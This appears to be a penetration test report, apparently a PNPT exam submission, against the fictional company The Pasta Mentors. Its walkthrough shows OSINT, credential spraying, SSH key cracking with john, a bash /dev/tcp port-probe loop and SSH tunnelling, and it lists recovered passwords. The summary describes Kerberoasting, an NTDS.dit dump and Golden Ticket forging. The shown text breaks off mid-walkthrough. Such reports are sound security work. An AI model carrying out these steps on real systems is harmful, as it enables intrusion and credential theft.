## 1. Cover Page

**INTERNAL PENETRATION TEST REPORT**

**Prepared For:** The Pasta Mentors (TPM)

**Prepared By:** Finnian Moore, TCM Security, Inc. (TCMS)

**Assessment Type:** Internal Penetration Test (Unannounced)

**Assessment Dates:** May 20, 2026 – May 27, 2026

**Report Version:** 1.0 – Final

**Classification:** CONFIDENTIAL

## 2. Confidentiality Statement

This document is the exclusive property of The Pasta Mentors and TCM Security (TCMS). This document contains proprietary and confidential information. Duplication, redistribution, or use, in whole or in part, in any form, requires consent of both The Pasta Mentors and TCMS.

The Pasta Mentors may share this document with auditors under non-disclosure agreements to demonstrate penetration test requirement compliance.

## 3. Disclaimer

A penetration test is considered a snapshot in time. The findings and recommendations reflect the information gathered during the assessment and not any changes or modifications made outside of that period.

Time-limited engagements do not allow for a full evaluation of all security controls. TCMS prioritized the assessment to identify the weakest security controls an attacker would exploit. TCMS recommends conducting similar assessments on an annual basis by internal or third-party assessors to ensure the continued success of the controls.

## 4. Contact Information

| Name | Title | Contact Information |
|---|---|---|
| Client Name |  |  |
| The Pasta Mentors | Client Point of Contact (CPOC) | Email: support@tcm-sec.com |
| TCM Security |  |  |
| Finnian Moore | Lead Penetration Tester | Email: finnian.moore@tcm-sec.com |
| TCM Security Staff | Technical Review |  |

## 5. Assessment Overview

### Engagement Summary

TCM Security (TCMS) was retained by The Pasta Mentors to conduct an unannounced internal penetration test against their production environment. The objective was to simulate a real-world attacker with internal network access to determine if full compromise of the Active Directory domain could be achieved. This assessment was conducted as a PNPT certification examination and followed industry-standard penetration testing methodologies.

### Testing Window

| Phase | Duration | Dates |
|---|---|---|
| Active Testing | 5 days (120 hours) | May 20, 2026 – May 25, 2026 |
| Reporting | 2 days (48 hours) | May 25, 2026 – May 27, 2026 |

### Testing Methodology

| Phase | Description |
|---|---|
| Reconnaissance | Passive and active information gathering, OSINT, network enumeration |
| Enumeration | Service identification, version detection, vulnerability scanning |
| Exploitation | Credential attacks, web application exploitation, initial access |
| Lateral Movement | Pivoting, credential reuse, service account abuse |
| Privilege Escalation | Local privilege escalation, domain privilege escalation |
| Post-Exploitation | Credential dumping, persistence mechanisms, impact validation |
| Reporting | Documentation, remediation guidance, executive summary |

### Reference Frameworks

This assessment aligned with the following industry standards:

- NIST SP 800-115 - Technical Guide to Information Security Testing and Assessment
- MITRE ATT&CK® Framework - Adversarial tactics and techniques mapping
- CVSS v3.1 - Common Vulnerability Scoring System for severity ratings
- PTES - Penetration Testing Execution Standard

## 6. Assessment Components & Attacker Profile

### Assessment Type

This engagement was an internal penetration test conducted from the perspective of a malicious actor with access to the internal network. No credentials or privileged information were provided prior to testing.

### Attacker Profile

| Attribute | Description |
|---|---|
| Initial Position | Unprivileged user with internal network access |
| Attack Vector | Compromised workstation, malicious insider, or breached perimeter |
| Objective | Achieve Domain Administrator privileges |
| Prior Knowledge | No prior knowledge of credentials or system configurations |

### Rationale for Unannounced Testing

The unannounced nature of this assessment provides maximum value to The Pasta Mentors by:

- Testing the organization's ability to detect and respond to real attacks
- Identifying gaps in monitoring and alerting capabilities
- Simulating the element of surprise that real attackers leverage
- Providing an accurate assessment of the organization's security posture

## 7. Finding Severity Ratings

| Severity | Definition |
|---|---|
| Critical | Exploitation is straightforward and usually results in system-level compromise. It is advised to form a plan of action and patch immediately. |
| High | Exploitation is more difficult but could cause elevated privileges and potentially a loss of data or downtime. It is advised to form a plan of action and patch as soon as possible. |
| Moderate | Vulnerabilities exist but are not exploitable or require extra steps such as social engineering. It is advised to form a plan of action and patch after high-priority issues have been resolved. |
| Low | Vulnerabilities are non-exploitable but would reduce an organization's attack surface. It is advised to form a plan of action and patch during the next maintenance window. |
| Informational | No vulnerability exists. Additional information is provided regarding items noticed during testing, strong controls, and additional documentation. |

## 8. Scope

### In-Scope Targets

Based on the Rules of Engagement agreement dated May 20, 2026, the following targets were authorized for testing:

- External Network: `10.10.155.0/24`
- Internal Network: `10.10.10.0/24`
- Domain: `thepastamentors.com`
- OSINT Target: `https://thepastamentors.com` (reconnaissance only)
- Password Changes: Permitted as needed for access

### Systems Identified in Scope

During testing, the following core systems were identified and assessed:

| Hostname | IP Address | Network | Description/Role | OS |
|---|---|---|---|---|
| mail | 10.10.155.5 / 10.10.10.5 | External / Internal | Linux Mail Server (iRedMail) | Ubuntu 18.04 |
| BYPASS | 10.10.10.25 | Internal Network | Windows Workstation | Windows 10 |
| PASSBACK | 10.10.10.35 | Internal Network | Windows Workstation | Windows 10 |
| SVC | 10.10.10.15 | Internal Network | Windows Workstation | Windows 10 |
| TPM-DC | 10.10.10.225 | Internal Network | Active Directory Domain Controller | Windows Server 2019 |

### Out of Scope

The following activities and targets were explicitly excluded from testing:

- Denial of Service (DoS) attacks - Risk of production disruption
- Phishing / Social Engineering - Out of scope per agreement
- Attacks against `https://thepastamentors.com` - Reconnaissance only - no exploitation permitted
- Physical security attacks - Out of scope per agreement

**IMPORTANT:** Per the Rules of Engagement, going out of scope would result in immediate termination of the testing environment. All testing was strictly confined to authorized targets.

## 9. Executive Summary

### Overview

TCM Security conducted an unannounced internal penetration test against The Pasta Mentors between May 20, 2026 and May 27, 2026. The assessment simulated a real-world attacker with internal network access, with the objective of determining whether full compromise of the Active Directory domain could be achieved.

### Key Finding

**Key Finding:** The assessment team successfully achieved full compromise of the The Pasta Mentors domain (`thepastamentors.com`). Domain Administrator privileges were obtained, the Active Directory database (`NTDS.dit`) was extracted, and a persistent Golden Ticket was created using the `KRBTGT` account hash, providing undetectable, long-term access to the entire domain.

### Attack Chain Summary

The compromise was achieved through a multi-stage attack chain leveraging multiple vulnerabilities and misconfigurations:

**1.OSINT and Information Disclosure:** Discovered staff email naming conventions, a web administrator contact (`leo@thepastamentors.com`), and historical email structures via historical archive analysis.

**2.External Infrastructure Enumeration:** Scanned the external boundary (`10.10.155.0/24`) and mapped out a dual-homed Linux email server (`10.10.155.5 / 10.10.10.5`) exposing administrative services.

**3.Web Application Brute Force:** Executed a credential spraying attack against the exposed `/` `iredadmin` web console using official context-aware wordlists, compromising the account of `ferruccio@thepastamentors.com`.

**4.Internal Information Leakage via Mail:** Analyzed compromised mailboxes to discover an encrypted SSH private key belonging to `adminuser`, alongside internal drafts leaking user passphrases (`P@55w0rd!`).

**5.Private Key Cracking and Pivot:** Cracked the SSH passphrase (`Password1`) locally using computational wordlists and leveraged it to log into the mail gateway via SSH, gaining a structural pivot into the internal network (`10.10.10.0/24`).

**6.Active Directory Active Scanning:** Conducted network and service mapping via the compromised Linux host, identifying internal targets including the domain controller `TPM-` `DC` (`10.10.10.225`).

**7.Service Account Exploitation (Kerberoasting):** Authenticated to the domain controller using Ferruccio's domain credentials via an SSH local port forward, requested Kerberos Ticket Granting Service (TGS) tickets for Kerberoastable service accounts, and cracked the hash of `NoodleSVC` to reveal its  password (`ch1ck3nnoodle`).

**8.Local Privilege Escalation and Account Overlap:** Used `NoodleSVC` to dump local LSA secrets on internal targets, uncovering a cleartext fallback password (`Pastaintheclear!`).

**9.Credential Harvesting via Network Shares:** Used domain access to browse the unsegmented `Help Desk Share`, locating a deployment PDF (`CDS_CS_Install-` `WS_C.01.10-U3.pdf`) containing hardcoded application credentials (`cds` / `OpenLab123`).

**10.Workstation Takeover:** Logged into target `PASSBACK` via RDP using the hardcoded credentials and found an unsecured proprietary application configuration tool (`pmcon`) that contained stored domain administrative credentials.

**11.Domain Controller Takeover:** Extracted the  password for `administrator@thepastamentors.com`(`IjustpassedmyP!N!P!T!`) through the connection utility, giving the team unconstrained Domain Administrator execution access via WinRM.

**12.Database Extraction & Persistence:** Dumps the entire Active Directory database via `ntdsutil` and forged a Golden Ticket via the `KRBTGT` NT hash to guarantee permanent, unauthenticated domain persistence.

### Business Impact

Complete compromise of the Active Directory domain represents the highest possible risk to the organization. An attacker with this level of access could:

- **Data Breach:** Exfiltrate all corporate data, financial tracking records, proprietary pasta recipes, and internal employee data.
- **Identity Theft:** Highjack any corporate identity across the network baseline to bypass auditing controls and establish false authorizations.
- **Operational Disruption:** Deploy destructive ransomware across all segmented systems, destroy the domain schema, or wipe operational databases, causing catastrophic downtime.
- **Persistent Access:** Maintain prolonged, silent access via unmonitored cryptographic Golden Tickets, rendering basic password resets ineffective.
- **Supply Chain Attack:** Leverage trusted communications, source code structures, and client records to pivot maliciously into vendor networks or client operations.

### Root Causes

The following systemic weaknesses enabled this compromise:

- **Weak Password Policy:** Lack of strong complexity rules or historical rotation policies allowed simple, easily guessable words to protect corporate assets.
- **Sensitive Data Exposure:**  credentials and highly sensitive application configurations were stored open on internal file shares and in local application directories.
- **Excessive Privileges:** Service accounts possessed overly broad local administration rights across multiple endpoints where they should have been tightly restricted.
- **Credential Reuse:** Legacy accounts and hardcoded implementation scripts reused highly privileged local configurations across multiple disjointed systems.
- **Insecure Application Design:** Internal operational tools saved enterprise domain administrative credentials in cleartext or easily reversibly encrypted input fields.
- **Insufficient Segmentation:** The absence of network isolation boundaries allowed an external-facing DMZ service to route traffic directly to the domain directory architecture.

### Strategic Recommendations

Immediate remediation priorities:

**1.Implement Enterprise Password Vaulting:** Enforce a zero-tolerance policy for cleartext credential storage on network shares, configuration utilities, or user desktops.

**2.Deploy Active Directory Hardening Policies:** Enforce a minimum 15-character password length, implement strict account lockouts, and restrict service account privileges via Managed Service Accounts (MSAs).

**3.Isolate the DMZ and Mail Gateways:** Strict firewall controls should block all direct routing layers between the dual-homed mail server and the internal Domain Directory framework.

**4.Implement Tiered Administrative Access:** Enforce administrative separation tiers to guarantee that local workstation vulnerabilities cannot lead to Domain Controller memory harvesting or credential extraction.

**5.Remediate Kerberoastable Service Accounts:** Transition all high-privilege service configurations to group Managed Service Accounts (gMSAs) using long, randomly generated 128-character keys.

**6.Deploy Continuous Security Monitoring:** Implement an Endpoint Detection and Response (EDR) platform alongside a centralized SIEM architecture to monitor, log, and alert on unusual Kerberos requests or administrative lateral movement.

## 10. Testing Timeline & Limitations

### Daily Activity Log

**Day 1 – May 20, 2026**

- Conducted passive and active OSINT targeting against `thepastamentors.com`.
- Mapped external boundary interfaces and located active host `10.10.155.5`.
- Performed directory fuzzing against the target web structure and discovered exposed management consoles (`/iredadmin`, `/netdata`).
- Consolidated internal target list matching employees discovered on public web layers.

**Day 2 – May 21, 2026**

- Executed context-based brute-force attacks against `/iredadmin`, compromising `ferruccio@thepastamentors.com`.
- Discovered a sensitive encrypted SSH key inside the internal webmail archives.
- Conducted computational private key cracking to recover the passphrase `Password1`.
- Authenticated successfully via SSH to `adminuser@10.10.155.5`, identifying a dual- homed interface pivot onto the internal production tier `10.10.10.0/24`.

**Day 3 – May 22, 2026**

- Ran internal network discovery scans and identified assets `10.10.10.15`, `10.10.10.25`, `10.10.10.35`, and `10.10.10.225`.
- Performed an internal Kerberoasting attack to retrieve and crack service tickets, compromising `thepastamentors.com\NoodleSVC`.
- Leveraged service credentials to dump local accounts, exposing an unsecured operational cleartext password wrapper (`Pastaintheclear!`).
- Enumerated the unsegmented domain `Help Desk Share` and located hardcoded application credentials within deployment documentation.

**Day 4 – May 23, 2026**

- Leveraged hardcoded setup profiles to gain local access into the internal workstation cluster via RDP.
- Extracted hidden Domain Controller administrative credentials stored insecurely within proprietary administration tools (`pmcon`).
- Authenticated as the primary domain administrator across `TPM-DC` via WinRM, taking complete control of the Active Directory domain.
- Extracted the comprehensive enterprise database backup (`NTDS.dit`) via native volume utilities.

**Day 5 – May 24, 2026**

- Executed comprehensive post-exploitation enumeration using graph analysis toolsets (`SharpHound`).
- Forged customized Kerberos Golden Tickets utilizing the recovered `KRBTGT` NT hash to validate persistent long-term authorization layout vectors.
- Conducted extensive cleanup processes across all internal targets to remove uploaded tools, scripts, and temporary diagnostic entries.
- Finalized technical capture review matrix.

### Technical Limitations

No significant technical limitations were encountered during testing that prevented achievement of assessment objectives. All in-scope systems were accessible and responsive.

### Scope Limitations

Per the Rules of Engagement:

- No attacks were performed against `https://thepastamentors.com` beyond passive reconnaissance
- No Denial of Service attacks were attempted
- No social engineering or phishing attacks were conducted

### Environmental Considerations

The testing environment was reset to its original state upon completion of the assessment. No persistent changes were made to production systems.

## 11. ATTACK NARRATIVE / DETAILED TECHNICAL WALKTHROUGH

### Phase 1: Reconnaissance and External Exploitation

**1.1 Public Web and Historical Data Harvesting** The engagement commenced with passive and active Open Source Intelligence (OSINT) gathering against the primary target domain, `thepastamentors.com`. An inspection of the public-facing website revealed critical personnel information, specifically on the homepage and "About Us" sections, exposing the names and direct contact emails of core staff members.

![Figure 1: ThePastaMentors.com homepage displaying the organization's address, operating hours, and the info@thepastamentors.com contact email.](assets/fig-001-thepastamentors-com-homepage-displaying-the-organization-s.png)

*Figure 1: ThePastaMentors.com homepage displaying the organization's address, operating hours, and the info@thepastamentors.com contact email.*

![Figure 2: The website footer indicating the Web Admin is "Leo Fusilli" with a hyperlink to leo@thepastamentors.com.](assets/fig-002-the-website-footer-indicating-the-web-admin.png)

*Figure 2: The website footer indicating the Web Admin is "Leo Fusilli" with a hyperlink to leo@thepastamentors.com.*

![Figure 3: The About Us page detailing "Owner & Executive Trainer Alessandra Fettuccini".](assets/fig-003-the-about-us-page-detailing-owner-executive.png)

*Figure 3: The About Us page detailing "Owner & Executive Trainer Alessandra Fettuccini".*

![Figure 4: The About Us page detailing "Sous Trainer Alanzo Bucatini".](assets/fig-004-the-about-us-page-detailing-sous-trainer.png)

*Figure 4: The About Us page detailing "Sous Trainer Alanzo Bucatini".*

![Figure 5: The About Us page detailing "Trainer Adriano Penne" and "Chefs in Training Ferruccio Tortellini and Giovanni Rigatoni".](assets/fig-005-the-about-us-page-detailing-trainer-adriano.png)

*Figure 5: The About Us page detailing "Trainer Adriano Penne" and "Chefs in Training Ferruccio Tortellini and Giovanni Rigatoni".*

Cross-referencing these names on LinkedIn confirmed the validity of the staff roster and matched their internal job titles.

![Figure 6: The LinkedIn company page for The Pasta Mentors showing two listed employees matching the website profiles.](assets/fig-006-the-linkedin-company-page-for-the-pasta.png)

*Figure 6: The LinkedIn company page for The Pasta Mentors showing two listed employees matching the website profiles.*

![Figure 7: Alanzo Bucatini and Alessandra Fettuccini's professional profiles confirming their active employment status.](assets/fig-007-alanzo-bucatini-and-alessandra-fettuccini-s-professional.png)

*Figure 7: Alanzo Bucatini and Alessandra Fettuccini's professional profiles confirming their active employment status.*

To map the external infrastructure footprint, the team utilized subdomain enumeration and technology profiling tools.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ sublist3r -d thepastamentors.com
[-] Enumerating subdomains now for thepastamentors.com
[-] Total Unique Subdomains Found: 1
www.thepastamentors.com
```

![Figure 8: Sublist3r output confirming the primary www subdomain.](assets/fig-008-sublist3r-output-confirming-the-primary-www-subdomain.png)

*Figure 8: Sublist3r output confirming the primary www subdomain.*

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ whatweb https://thepastamentors.com --aggression 1
https://www.thepastamentors.com/ [200 OK]
Email[info@thepastamentors.com,leo@thepastamentors.com]
```

![Figure 9: WhatWeb analysis extracting the public email addresses from the site's metadata.](assets/fig-009-whatweb-analysis-extracting-the-public-email-addresses.png)

*Figure 9: WhatWeb analysis extracting the public email addresses from the site's metadata.*

Further DNS queries revealed the external IP address blocks and confirmed the registrar structure.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ dig any thepastamentors.com @8.8.8.8
;; ANSWER SECTION:
thepastamentors.com. 3600 IN A 185.230.63.186
thepastamentors.com. 3600 IN A 185.230.63.107
thepastamentors.com. 3600 IN A 185.230.63.171
```

![Figure 10: DNS records resolving to the 185.230.63.X external IP range.](assets/fig-010-dns-records-resolving-to-the-185-230.png)

*Figure 10: DNS records resolving to the 185.230.63.X external IP range.*

![Figure 11: MX record queries mapping the authoritative origin to WixDNS.](assets/fig-011-mx-record-queries-mapping-the-authoritative-origin.png)

*Figure 11: MX record queries mapping the authoritative origin to WixDNS.*

![Figure 12: WHOIS database records confirming the organizational registration.](assets/fig-012-whois-database-records-confirming-the-organizational-registration.png)

*Figure 12: WHOIS database records confirming the organizational registration.*

Traditional scraping tools yielded no additional hidden parameters, but historical web archive analysis via the Wayback Machine successfully recovered decommissioned email addresses (Mario Linguine) and validated the overall corporate naming convention (Firstname@thepastamentors.com).

![Figure 13: TheHarvester failing to discover hidden IPs or emails.](assets/fig-013-theharvester-failing-to-discover-hidden-ips-or.png)

*Figure 13: TheHarvester failing to discover hidden IPs or emails.*

![Figure 14: A 2021 web archive snapshot revealing postmaster@thepastamentors.com.](assets/fig-014-a-2021-web-archive-snapshot-revealing-postmaster.png)

*Figure 14: A 2021 web archive snapshot revealing postmaster@thepastamentors.com.*

![Figure 15: A 2022 web archive snapshot revealing alessandra@thepastamentors.com.](assets/fig-015-a-2022-web-archive-snapshot-revealing-alessandra.png)

*Figure 15: A 2022 web archive snapshot revealing alessandra@thepastamentors.com.*

![Figure 16: A 2022 snapshot revealing alanzo, adriano, and a legacy employee named Mario Linguine.](assets/fig-016-a-2022-snapshot-revealing-alanzo-adriano-and.png)

*Figure 16: A 2022 snapshot revealing alanzo, adriano, and a legacy employee named Mario Linguine.*

The team compiled these findings into a unified target user list for future credential attacks.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4/userlists]
└─$ cat emails.txt
leo@thepastamentors.com
alessandra@thepastamentors.com
alanzo@thepastamentors.com
adriano@thepastamentors.com
ferruccio@thepastamentors.com
giovanni@thepastamentors.com
mario@thepastamentors.com
info@thepastamentors.com
```

![Figure 17: The finalized list of target email addresses derived from OSINT gathering.](assets/fig-017-the-finalized-list-of-target-email-addresses.png)

*Figure 17: The finalized list of target email addresses derived from OSINT gathering.*

**1.2 Boundary Mapping and Web App Brute Force**

Testing shifted to the provided external scope. An initial ping sweep and port scan against `10.10.155.0/24` identified an active host at `10.10.155.5` acting as a mail server.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ ping -c 4 10.10.155.5
64 bytes from 10.10.155.5: icmp_seq=1 ttl=63 time=19.6 ms
```

![Figure 18: Successful ICMP ping to the 10.10.155.5 boundary host.](assets/fig-018-successful-icmp-ping-to-the-10-10.png)

*Figure 18: Successful ICMP ping to the 10.10.155.5 boundary host.*

![Figure 19: Nmap ping sweep confirming mail.thepastamentors.com is up.](assets/fig-019-nmap-ping-sweep-confirming-mail-thepastamentors-com.png)

*Figure 19: Nmap ping sweep confirming mail.thepastamentors.com is up.*

Detailed service enumeration revealed exposed SSH, HTTP/HTTPS, and Mail (SMTP/POP3/ IMAP) services.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ nmap -p- -sV -sC 10.10.155.5
22/tcp  open  ssh      OpenSSH 7.6p1 Ubuntu 4ubuntu0.7
25/tcp  open  smtp     Postfix smtpd
80/tcp  open  http     nginx
110/tcp open  pop3     Dovecot pop3d
143/tcp open  imap     Dovecot imapd
443/tcp open  ssl/http nginx
| ssl-cert: Subject: commonName=mail.thepastamentors.com/
organizationName=mail.thepastamentors.com/
stateOrProvinceName=GuangDong/countryName=CN
```

![Figure 20: First half of the comprehensive Nmap service scan output.](assets/fig-020-first-half-of-the-comprehensive-nmap-service.png)

*Figure 20: First half of the comprehensive Nmap service scan output.*

![Figure 21: Second half of the Nmap service scan output showing open mail ports.](assets/fig-021-second-half-of-the-nmap-service-scan.png)

*Figure 21: Second half of the Nmap service scan output showing open mail ports.*

Navigating to the web services identified a Roundcube webmail interface and an iRedAdmin management portal.

![Figure 22: The Roundcube webmail login portal discovered on the mail server.](assets/fig-022-the-roundcube-webmail-login-portal-discovered-on.png)

*Figure 22: The Roundcube webmail login portal discovered on the mail server.*

![Figure 23: Certificate details for mail.thepastamentors.com.](assets/fig-023-certificate-details-for-mail-thepastamentors-com.png)

*Figure 23: Certificate details for mail.thepastamentors.com.*

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ gobuster dir -u https://10.10.155.5 -w /usr/share/
wordlists/dirb/common.txt -k
/mail (Status: 301) [--> https://10.10.155.5/mail/]
/robots.txt (Status: 200)
```

![Figure 24: Gobuster directory enumeration discovering the /mail path.](assets/fig-024-gobuster-directory-enumeration-discovering-the-mail-path.png)

*Figure 24: Gobuster directory enumeration discovering the /mail path.*

![Figure 25: The robots.txt file disallowing indexing.](assets/fig-025-the-robots-txt-file-disallowing-indexing.png)

*Figure 25: The robots.txt file disallowing indexing.*

A secondary, more exhaustive directory brute-force scan discovered additional management endpoints:

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_2]
└─$ gobuster dir -u https://10.10.155.5 -w /usr/share/
wordlists/seclists/Discovery/Web-Content/raft-large-
directories.txt -k -t 50
/iredadmin (Status: 200)
/sogo (Status: 302) [--> https://10.10.155.5/SOGo]
/netdata (Status: 301) [--> https://10.10.155.5/netdata/]
```

![Figure 26: Gobuster discovering the /iredadmin and /netdata directories.](assets/fig-026-gobuster-discovering-the-iredadmin-and-netdata-directories.png)

*Figure 26: Gobuster discovering the /iredadmin and /netdata directories.*

![Figure 27: SOGo web interface returning a 502 Bad Gateway error.](assets/fig-027-sogo-web-interface-returning-a-502-bad.png)

*Figure 27: SOGo web interface returning a 502 Bad Gateway error.*

![Figure 28: The iRedAdmin login portal interface.](assets/fig-028-the-iredadmin-login-portal-interface.png)

*Figure 28: The iRedAdmin login portal interface.*

![Figure 29: The netdata monitoring dashboard prompting for authentication.](assets/fig-029-the-netdata-monitoring-dashboard-prompting-for-authentication.png)

*Figure 29: The netdata monitoring dashboard prompting for authentication.*

Using the compiled target user list and a standard common passwords list, a credential spraying attack was launched against the `/iredadmin/` portal using `ffuf`. The attack successfully matched `ferruccio@thepastamentors.com` with the password `Winter2023!`.

```text
[Status: 303, Size: 0, Words: 1, Lines: 1, Duration: 142ms]
| URL | https://thepastamentors.com/iredadmin/
| --> | https://thepastamentors.com/iredadmin/dashboard?
checknew
U: ferruccio@thepastamentors.com
W: Winter2023!
```

![Figure 30: Successful credential spray attack identifying valid credentials for Ferruccio.](assets/fig-030-successful-credential-spray-attack-identifying-valid-credentials.png)

*Figure 30: Successful credential spray attack identifying valid credentials for Ferruccio.*

Using these credentials, the team authenticated into the iRedAdmin dashboard, granting oversight of the internal mail domains and users.

![Figure 31: The iRedAdmin administrative dashboard interface.](assets/fig-031-the-iredadmin-administrative-dashboard-interface.png)

*Figure 31: The iRedAdmin administrative dashboard interface.*

![Figure 32: The Admins tab revealing Ferruccio, Giovanni, and postmaster as domain admins.](assets/fig-032-the-admins-tab-revealing-ferruccio-giovanni-and.png)

*Figure 32: The Admins tab revealing Ferruccio, Giovanni, and postmaster as domain admins.*

![Figure 33: The Domains and Accounts tab showing all configured user mailboxes.](assets/fig-033-the-domains-and-accounts-tab-showing-all.png)

*Figure 33: The Domains and Accounts tab showing all configured user mailboxes.*

### Phase 2: Internal Pivoting and Workstation Exploitation

**2.1 Webmail Analysis and Key Cracking** The team utilized administrative privileges in iRedAdmin to alter the password for the `giovanni@thepastamentors.com` account to a known value (`Password123!`), allowing access to his internal webmail.

![Figure 34: Giovanni's user profile within the iRedAdmin interface.](assets/fig-034-giovanni-s-user-profile-within-the-iredadmin.png)

*Figure 34: Giovanni's user profile within the iRedAdmin interface.*

![Figure 35: Successfully changing Giovanni's password to access his mailbox.](assets/fig-035-successfully-changing-giovanni-s-password-to-access.png)

*Figure 35: Successfully changing Giovanni's password to access his mailbox.*

Logging into Ferruccio's and Giovanni's Roundcube webmail instances revealed critical internal communications. The Postmaster had sent Giovanni a highly sensitive encrypted RSA private key to access the internal web server.

![Figure 36: An email in Ferruccio's inbox referencing a server handover to Giovanni.](assets/fig-036-an-email-in-ferruccio-s-inbox-referencing.png)

*Figure 36: An email in Ferruccio's inbox referencing a server handover to Giovanni.*

![Figure 37: Internal email correspondence in Giovanni's inbox.](assets/fig-037-internal-email-correspondence-in-giovanni-s-inbox.png)

*Figure 37: Internal email correspondence in Giovanni's inbox.*

![Figure 38: An email from the Postmaster containing an encrypted SSH private key.](assets/fig-037-internal-email-correspondence-in-giovanni-s-inbox.png)

*Figure 38: An email from the Postmaster containing an encrypted SSH private key.*

![Figure 39: The full encrypted RSA private key provided for administrative server access.](assets/fig-039-the-full-encrypted-rsa-private-key-provided.png)

*Figure 39: The full encrypted RSA private key provided for administrative server access.*

A review of Giovanni's drafts folder exposed a  password wrapper (`P@55w0rd!`) alongside the target system username (`adminuser`).

![Figure 40: A draft email leaking Giovanni's password and the "adminuser" account.](assets/fig-040-a-draft-email-leaking-giovanni-s-password.png)

*Figure 40: A draft email leaking Giovanni's password and the "adminuser" account.*

![Figure 41: Additional draft email communications inside Giovanni's mailbox.](assets/fig-041-additional-draft-email-communications-inside-giovanni-s.png)

*Figure 41: Additional draft email communications inside Giovanni's mailbox.*

The team also reset the `postmaster@thepastamentors.com` account to audit the deleted items folder. This revealed a secondary encrypted RSA private key belonging to `mario@thepastamentors.com`.

![Figure 42: Resetting the postmaster password within iRedAdmin.](assets/fig-042-resetting-the-postmaster-password-within-iredadmin.png)

*Figure 42: Resetting the postmaster password within iRedAdmin.*

![Figure 43: An email in the postmaster's trash containing Luigi's SSH key.](assets/fig-043-an-email-in-the-postmaster-s-trash.png)

*Figure 43: An email in the postmaster's trash containing Luigi's SSH key.*

![Figure 44: The full RSA key for Luigi located in the postmaster's trash.](assets/fig-044-the-full-rsa-key-for-luigi-located.png)

*Figure 44: The full RSA key for Luigi located in the postmaster's trash.*

![Figure 45: An undelivered mail report verifying internal system routing paths.](assets/fig-045-an-undelivered-mail-report-verifying-internal-system.png)

*Figure 45: An undelivered mail report verifying internal system routing paths.*

The first encrypted key (`id_rsa`) was saved locally and passed to a cryptographic cracking utility. The passphrase (`Password1`) was successfully recovered via dictionary cracking.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ ssh2john ~/PNPT/Attempt_4/id_rsa > ~/PNPT/Attempt_4/
key_hash.txt
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ~/PNPT/
Attempt_4/key_hash.txt
Password1        (/home/kali/PNPT/Attempt_4/id_rsa)
```

![Figure 46: The encrypted RSA private key saved locally.](assets/fig-046-the-encrypted-rsa-private-key-saved-locally.png)

*Figure 46: The encrypted RSA private key saved locally.*

![Figure 47:Extracting the cryptographic hash from the RSA key using ssh2john.](assets/fig-047-extracting-the-cryptographic-hash-from-the-rsa.png)

*Figure 47:Extracting the cryptographic hash from the RSA key using ssh2john.*

![Figure 48: John the Ripper successfully cracking the passphrase.](assets/fig-048-john-the-ripper-successfully-cracking-the-passphrase.png)

*Figure 48: John the Ripper successfully cracking the passphrase.*

With the cracked key, the team established an SSH session as `adminuser` on the gateway host `10.10.155.5`.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ ssh -i id_rsa adminuser@10.10.155.5
Enter passphrase for key 'id_rsa':
adminuser@mail:~$ whoami
adminuser
```

![Figure 49: Successful SSH authentication to the mail server as adminuser.](assets/fig-049-successful-ssh-authentication-to-the-mail-server.png)

*Figure 49: Successful SSH authentication to the mail server as adminuser.*

**2.2 Network Pivoting and Internal Discovery**

Enumerating the compromised gateway host revealed a dual-homed configuration, providing direct network routing into the internal production segment (`10.10.10.0/24`).

```text
adminuser@mail:~$ ip a
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9001 qdisc mq
state UP group default qlen 1000
    inet 10.10.155.5/24 brd 10.10.155.255 scope global
dynamic eth0
3: eth1: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9001 qdisc mq
state UP group default qlen 1000
    inet 10.10.10.5/24 brd 10.10.10.255 scope global dynamic
eth1
```

![Figure 50: Identification of the dual-homed internal interface 10.10.10.5.](assets/fig-050-identification-of-the-dual-homed-internal-interface.png)

*Figure 50: Identification of the dual-homed internal interface 10.10.10.5.*

A ping sweep across the internal interface identified multiple active workstations and the domain controller.

```text
adminuser@mail:~$ for i in {1..254}; do ping -c 1 -W 1
10.10.10.$i | grep "64 bytes" | cut -d " " -f 4 | sed
"s/://"; done
10.10.10.1 10.10.10.5 10.10.10.15 10.10.10.25 10.10.10.35
10.10.10.225
```

![Figure 51: A bash ping sweep revealing active internal network hosts.](assets/fig-051-a-bash-ping-sweep-revealing-active-internal.png)

*Figure 51: A bash ping sweep revealing active internal network hosts.*

![Figure 52: Detailed ping responses from the internal targets.](assets/fig-052-detailed-ping-responses-from-the-internal-targets.png)

*Figure 52: Detailed ping responses from the internal targets.*

Service enumeration identified active SMB, LDAP, and Kerberos services across the target range, pinpointing `10.10.10.225`as the domain controller (`TPM-DC`).

```text
adminuser@mail:~$ for host in 10.10.10.1 10.10.10.15
10.10.10.25 10.10.10.35 10.10.10.225; do
> echo "= Targeting: $host ="
> timeout 1 bash -c "</dev/tcp/$host/445" 2>/dev/null && echo
"  [+] SMB Open"
...
= Targeting: 10.10.10.225 =
  [+] SMB Open
  [+] Kerberos Open
  [+] LDAP Open
  [+] RDP Open
```

![Figure 53: Bash script identifying open SMB, RDP, and LDAP ports across internal targets.](assets/fig-053-bash-script-identifying-open-smb-rdp-and.png)

*Figure 53: Bash script identifying open SMB, RDP, and LDAP ports across internal targets.*

To interact with the internal Active Directory services directly, a dynamic port-forwarding tunnel was established through the SSH session via proxychains.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ ssh -i id_rsa -L 8888:10.10.10.225:88
adminuser@10.10.155.5
```

![Figure 54: Establishing an SSH tunnel to route traffic to the Domain Controller.](assets/fig-054-establishing-an-ssh-tunnel-to-route-traffic.png)

*Figure 54: Establishing an SSH tunnel to route traffic to the Domain Controller.*

With the tunnel established, a Kerberos enumeration script verified the valid target user list against the domain controller.

```text
